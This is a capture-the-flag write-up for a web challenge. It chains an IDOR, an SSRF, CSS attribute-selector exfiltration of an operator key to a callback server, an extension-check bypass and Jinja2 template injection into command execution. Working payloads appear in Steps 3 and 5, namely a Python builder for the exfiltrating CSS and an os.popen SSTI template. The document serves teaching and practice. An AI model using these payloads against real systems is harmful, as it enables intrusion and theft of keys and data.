# Naisen

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | web |
| Points | 300 (32 solves) |
| Flag | `HLB2026{...}` |

> Accès analyste : vous voyez toute la flotte, vous n'ouvrez rien. Le moteur qui fabrique les rapports reste muré à l'intérieur de la console. Trouvez le chemin jusqu'à lui.
>
> `a.rhone` / `analyst2026`

*Spectre Ops* is a Flask console. Our analyst account sees the whole fleet but can't open a single report. The report engine runs as an internal service we can't reach. The way in took four bugs chained together, and the third one was the hardest: stealing an operator key from a browser that doesn't run JavaScript, using only CSS.

## Step 1: the roadmap, through an IDOR

`/api/taskings` lists one tasking for our account. Asking for the others by ID directly, `/api/taskings/2` to `/api/taskings/6`, works for all of them, whoever owns them. Tasking 4 reads like an internal memo:

```text
générateur interne http://render:9000 (template_path sous /srv/attach) ;
relecture opérateur depuis la console interne http://web:8000
```

That gave us three facts: a renderer at `render:9000` that takes a `template_path` under `/srv/attach`, an internal console at `web:8000`, and an operator who reviews things from that console.

## Step 2: reaching the inside, through an SSRF

The console has a feature to fetch a URL for a report: `POST /generator/fetch` with a `url` field. The server makes the GET request itself and shows us the response. It happily reaches `render:9000`, `web:8000` and even `db:3306`.

So we asked the renderer for a report:

```text
POST /generator/fetch   url=http://render:9000/render
-> {"error":"clé opérateur requise"}
```

We needed an operator key.

## Step 3: stealing the operator key with CSS

### Where the key lives

Every 404 page of the console (served with status 200) contains this element:

```html
<span id="sig" data-k="OPK-xxxxxxxxxxxxxxxx">
```

For us, the value is masked. For an operator, it's the real key. And the masked value itself is refused by the renderer: we tried.

We can make an operator look at a page: when we submit a report with a `source_url`, an automated reviewer opens that URL from `web:8000` with an operator session. A probe showed it was HeadlessChrome, that it could reach a callback server of ours, and that **it doesn't run JavaScript**. So no XSS. If we want to read `data-k` from inside its browser, CSS is all we have.

### Getting our CSS into the page

The 404 page loads its stylesheet with a relative link to `console.css`. We first tried to place our own `console.css` in our attachments folder, but from `web:8000` the attachment isn't served, and the CSS request just becomes another 404.

The trick that worked uses the 404 itself. A 404 page **prints the requested path back**. If the path is valid CSS, the 404 page can be loaded as a stylesheet. So we send the reviewer to:

```text
http://web:8000/<our CSS, URL-encoded>/trigger
```

The browser loads that 404 page, sees the relative `console.css` link, and resolves it to `http://web:8000/<our CSS>/console.css`. That's another 404, whose body contains our path, so our CSS. Chrome parses it as a stylesheet.

The page around our path is HTML, not CSS, so we framed it:

- the path starts with `x{}`, an empty rule that absorbs whatever HTML comes before;
- then our real rules;
- then `/*`, which opens a comment and swallows the rest of the HTML.

Chrome's CSS parser skips the garbage, keeps our rules, and applies them to the 404 page the reviewer is looking at, the one with the real key.

### Reading the key one bit at a time

CSS can't read an attribute, but it can test it. `[data-k^="OPK-1"]` matches if the key starts with `OPK-1`, and `[data-k$="d"]` if it ends with `d`. If a rule matches and sets a `background-image: url(...)` pointing to our server, the browser makes a request we can see.

The key has 16 hexadecimal characters after `OPK-`. Testing the 16 possible characters with one rule each would work. To need fewer rounds of the reviewer, the script got two characters per round and encoded each one in binary:

- one side guesses the **next character from the left** with `^=`, the other the **next character from the right** with `$=`;
- each candidate character has an index from 0 to 15, so 4 bits;
- for each bit, one rule matches all the characters with that bit set, and sets a CSS variable to a callback URL (`/<round>b`, `/<round>c`…);
- all the variables go into a single `background-image` list on `#sig`, so every rule that matched triggers its own request.

The callbacks we receive spell the character's index in binary. One problem: the character `0` has index 0, so no bit is set and no callback comes back, which looks exactly like the round failing. An extra rule matches `0` explicitly and sends its own callback, so we can tell "the character is 0" from "nothing happened".

Here is how one side of a round is built, simplified from `extract-opk.py`:

```python
css = ["x{}"]
# "0" gets its own callback, to tell it apart from a missing answer
css.append(f':is([data-k^="OPK-{known}0"]){{--a:url({CALLBACK}/{n}a)}}')
for bit, marker in enumerate("bcde"):
    chars = [c for i, c in enumerate("0123456789abcdef") if i & (1 << bit)]
    group = ",".join(f'[data-k^="OPK-{known}{c}"]' for c in chars)
    css.append(f":is({group}){{--{marker}:url({CALLBACK}/{n}{marker})}}")
css.append("#sig{background-image:var(--a,none),var(--b,none),var(--c,none),var(--d,none),var(--e,none)}")
css.append("/*")
source_url = "http://web:8000/" + quote("".join(css)) + "/trigger"
```

(The real script also escapes values starting with a digit, because CSS identifiers can't start with one.)

At two characters per round, sixteen characters take eight rounds. The script recovered the whole key:

```text
OPK-1841b26c2f0c458d
```

## Step 4: the renderer's template check

With the key, the renderer accepts our requests and checks `template_path`:

1. it must start with `/srv/attach`, checked on the raw string, **before** normalisation, so `/srv/attach/../..` would pass;
2. it must contain `.tpl`;
3. the file must exist;
4. then the file is rendered as a **Jinja2 template**.

Rendering a file we control would give us server-side template injection. Our attachments land in `/srv/attach/a.rhone/`, but the upload form refuses the `.tpl` extension. The way around is in check 2: the renderer looks for `.tpl` **anywhere** in the path, not at the end. So we uploaded:

```text
pwn.tpl.txt
```

The upload sees a `.txt` file and accepts it. The renderer sees `.tpl` in the name and renders it.

## Step 5: from template to flag

We tested with `{{7*7}}`, which came back as `49`. Then a real payload in `pwn.tpl.txt`:

```jinja
{{ cycler.__init__.__globals__.os.popen('id; env').read() }}
```

- `cycler` is an object Jinja2 always provides to templates.
- `cycler.__init__.__globals__` is the global namespace of the Python module that defines it, and that module imported `os`.
- `os.popen(...).read()` runs a shell command and returns its output.

Rendered through the SSRF:

```text
POST /generator/fetch
url=http://render:9000/render?key=OPK-1841b26c2f0c458d&template_path=/srv/attach/a.rhone/pwn.tpl.txt
```

We were running commands as `ctfuser` (uid 10001). The flag was in the environment and in `/home/ctfuser/flag.txt`.

## What didn't work

Before the CSS route, the notes list a long series of dead ends. The most telling ones:

- **Forging an operator session.** The Flask session cookie only holds `{"uid": 1}`, but its secret wasn't in `flask-unsign`'s list of about 56,000 common secrets, nor in a small list built from the challenge's context.
- **Injection on the login.** No SQL injection (manual and with `sqlmap`), no NoSQL tricks, no duplicate fields.
- **JavaScript in the reviewer.** `source_url` accepts `javascript:` links, but the CSP blocks the click and the automated browser refuses to navigate to that scheme. HTML uploaded as `.jpg`, `.json` or `.css` doesn't execute either.
- **Request smuggling on nginx.** Duplicate `Content-Length`, CL.TE, TE.CL and obfuscated `Transfer-Encoding` were all rejected.
- **Timing the key check.** The renderer's key comparison didn't leak anything through response times.

## The chain in short

1. **IDOR** on `/api/taskings/<id>`: the internal map.
2. **SSRF** on `/generator/fetch`: a way to the renderer.
3. **CSS exfiltration**: a 404 page reused as a stylesheet, and attribute selectors that leak the operator key from a browser without JavaScript.
4. **Weak extension check**: `.tpl` searched anywhere in the name, so `pwn.tpl.txt` passes both the upload and the renderer.
5. **Jinja2 SSTI**: command execution and the flag.
